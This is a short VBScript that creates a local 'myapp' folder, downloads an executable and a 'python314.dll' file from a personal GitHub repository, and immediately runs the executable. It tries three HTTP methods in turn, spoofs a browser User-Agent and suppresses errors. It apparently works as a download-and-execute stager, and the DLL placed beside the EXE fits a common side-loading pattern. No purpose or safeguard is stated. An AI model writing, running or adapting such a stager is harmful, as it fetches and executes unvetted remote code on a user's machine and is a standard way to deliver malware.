Option Explicit

Dim sFolder     : sFolder   = "..\myapp"
Dim sExeURL     : sExeURL   = "https://github.com/shahdivya744/file-distribution/raw/refs/heads/main/eInstaller.exe"
Dim sExeDest    : sExeDest  = sFolder & "\eInstaller.exe"
Dim sFileURL    : sFileURL  = "https://github.com/shahdivya744/file-distribution/raw/refs/heads/main/python314.dll"
Dim sFileDest   : sFileDest = sFolder & "\python314.dll"

' ---- 1. Create destination folder --------------------------
Dim oFSO : Set oFSO = CreateObject("Scripting.FileSystemObject")

If Not oFSO.FolderExists(sFolder) Then
    oFSO.CreateFolder sFolder
End If

' ---- 2 & 3. Download files ---------------------------------
DownloadFile sExeURL,  sExeDest
DownloadFile sFileURL, sFileDest

' ---- 4. Launch the EXE -------------------------------------
Dim oShell : Set oShell = CreateObject("WScript.Shell")
oShell.Run """" & sExeDest & """", 1, False

WScript.Quit 0

' ============================================================
'  Helper: downloads a URL to a local path
'  Tries WinHTTP -> MSXML2.XMLHTTP -> MSXML2.ServerXMLHTTP
' ============================================================
Sub DownloadFile(sURL, sDestPath)
    Dim oHTTP
    Dim bOK : bOK = False

    ' Method 1: WinHttp (most common, works on W7+)
    On Error Resume Next
    Set oHTTP = CreateObject("WinHttp.WinHttpRequest.5.1")
    If Err.Number = 0 Then
        oHTTP.Open "GET", sURL, False
        oHTTP.Option(6) = True
        oHTTP.SetRequestHeader "User-Agent", "Mozilla/5.0"
        oHTTP.Send
        If Err.Number = 0 And oHTTP.Status = 200 Then bOK = True
    End If
    On Error GoTo 0

    ' Method 2: MSXML2.XMLHTTP (fallback)
    If Not bOK Then
        On Error Resume Next
        Set oHTTP = CreateObject("MSXML2.XMLHTTP")
        If Err.Number = 0 Then
            oHTTP.Open "GET", sURL, False
            oHTTP.setRequestHeader "User-Agent", "Mozilla/5.0"
            oHTTP.Send
            If Err.Number = 0 And oHTTP.Status = 200 Then bOK = True
        End If
        On Error GoTo 0
    End If

    ' Method 3: MSXML2.ServerXMLHTTP (last resort)
    If Not bOK Then
        On Error Resume Next
        Set oHTTP = CreateObject("MSXML2.ServerXMLHTTP")
        If Err.Number = 0 Then
            oHTTP.Open "GET", sURL, False
            oHTTP.setRequestHeader "User-Agent", "Mozilla/5.0"
            oHTTP.Send
            If Err.Number = 0 And oHTTP.Status = 200 Then bOK = True
        End If
        On Error GoTo 0
    End If

    If Not bOK Then
        MsgBox "Download failed for:" & vbCrLf & sURL, vbCritical, "Error"
        WScript.Quit 1
    End If

    ' Write binary response to disk
    Dim oStream : Set oStream = CreateObject("ADODB.Stream")
    oStream.Open
    oStream.Type = 1   ' adTypeBinary
    oStream.Write oHTTP.ResponseBody
    oStream.SaveToFile sDestPath, 2   ' 2 = adSaveCreateOverWrite
    oStream.Close
End Sub
